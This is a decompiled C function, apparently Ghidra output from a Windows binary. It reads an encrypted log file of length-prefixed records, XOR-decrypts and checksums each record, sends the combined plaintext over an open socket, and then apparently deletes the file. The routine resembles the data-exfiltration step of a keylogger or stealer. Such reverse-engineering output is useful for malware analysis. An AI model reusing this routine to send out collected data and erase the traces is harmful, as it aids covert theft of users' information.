// FUN_00567530 at 00567530

void FUN_00567530(void)

{
  FILE *_File;
  long lVar1;
  size_t sVar2;
  char *_DstBuf;
  byte *pbVar3;
  char *pcVar4;
  uint uVar5;
  int iVar6;
  int len;
  int iVar7;
  char *pcVar8;
  undefined1 local_14;
  undefined1 local_13;
  undefined1 local_12;
  uint local_10;
  FILE *local_c;
  char *local_8;
  int local_4;
  
  local_14 = 0x72;
  local_13 = 0x62;
  local_12 = 0;
  _File = (FILE *)FUN_005cb659(&DAT_00719bdc,&local_14);
  if (_File != (FILE *)0x0) {
    local_c = _File;
    _fseek(_File,0,2);
    lVar1 = _ftell(_File);
    _fseek(_File,0,0);
    local_8 = _malloc(lVar1 + 2);
    *local_8 = '\0';
    uVar5 = _File->_flag;
    len = 0;
    while( true ) {
      if (((((uVar5 & 0x10) != 0) || ((uVar5 & 0x20) != 0)) ||
          (sVar2 = _fread(&local_4,4,1,_File), sVar2 == 0)) ||
         (sVar2 = _fread(&local_10,4,1,_File), sVar2 == 0)) goto LAB_00567719;
      local_10 = local_10 ^ 0x70f33a5f;
      _DstBuf = _malloc(local_10 + 1);
      sVar2 = _fread(_DstBuf,1,local_10,_File);
      if (sVar2 != local_10) goto LAB_00567719;
      _DstBuf[local_10] = '\0';
      iVar7 = 0;
      PTR_DAT_00719bf8 = &DAT_00719bbc;
      pbVar3 = &DAT_00719bbc;
      if (0 < (int)local_10) {
        do {
          _DstBuf[iVar7] = _DstBuf[iVar7] ^ *pbVar3;
          pbVar3 = pbVar3 + 1;
          if (*pbVar3 == 0) {
            pbVar3 = &DAT_00719bbc;
          }
          iVar7 = iVar7 + 1;
        } while (iVar7 < (int)local_10);
      }
      iVar6 = 0;
      iVar7 = 0;
      if (0 < (int)local_10) {
        do {
          iVar6 = (int)_DstBuf[iVar7] + iVar6 * -0x63306ce7;
          iVar7 = iVar7 + 1;
        } while (iVar7 < (int)local_10);
      }
      if (local_4 != iVar6) break;
      iVar7 = 0;
      PTR_DAT_00719bf8 = &DAT_00719bac;
      pbVar3 = &DAT_00719bac;
      if (0 < (int)local_10) {
        do {
          _DstBuf[iVar7] = _DstBuf[iVar7] ^ *pbVar3;
          pbVar3 = pbVar3 + 1;
          if (*pbVar3 == 0) {
            pbVar3 = &DAT_00719bac;
          }
          iVar7 = iVar7 + 1;
        } while (iVar7 < (int)local_10);
      }
      pcVar4 = _DstBuf;
      pcVar8 = local_8 + len;
      for (uVar5 = local_10 >> 2; uVar5 != 0; uVar5 = uVar5 - 1) {
        *(undefined4 *)pcVar8 = *(undefined4 *)pcVar4;
        pcVar4 = pcVar4 + 4;
        pcVar8 = pcVar8 + 4;
      }
      for (uVar5 = local_10 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
        *pcVar8 = *pcVar4;
        pcVar4 = pcVar4 + 1;
        pcVar8 = pcVar8 + 1;
      }
      pcVar4 = local_8 + len + local_10;
      *(undefined4 *)pcVar4 = DAT_00719bec;
      *(undefined2 *)(pcVar4 + 4) = DAT_00719bf0;
      pcVar4[6] = DAT_00719bf2;
      len = len + local_10 + 7;
      _free(_DstBuf);
      uVar5 = local_c->_flag;
      _File = local_c;
    }
    _free(_DstBuf);
    _File = local_c;
LAB_00567719:
    _fclose(_File);
    local_10 = send(DAT_00719ba8,local_8,len,0);
    if ((int)local_10 < 1) {
      closesocket(DAT_00719ba8);
      DAT_00719ba8 = 0xffffffff;
      return;
    }
    FUN_005cb5d3(&DAT_00719bdc);
  }
  return;
}

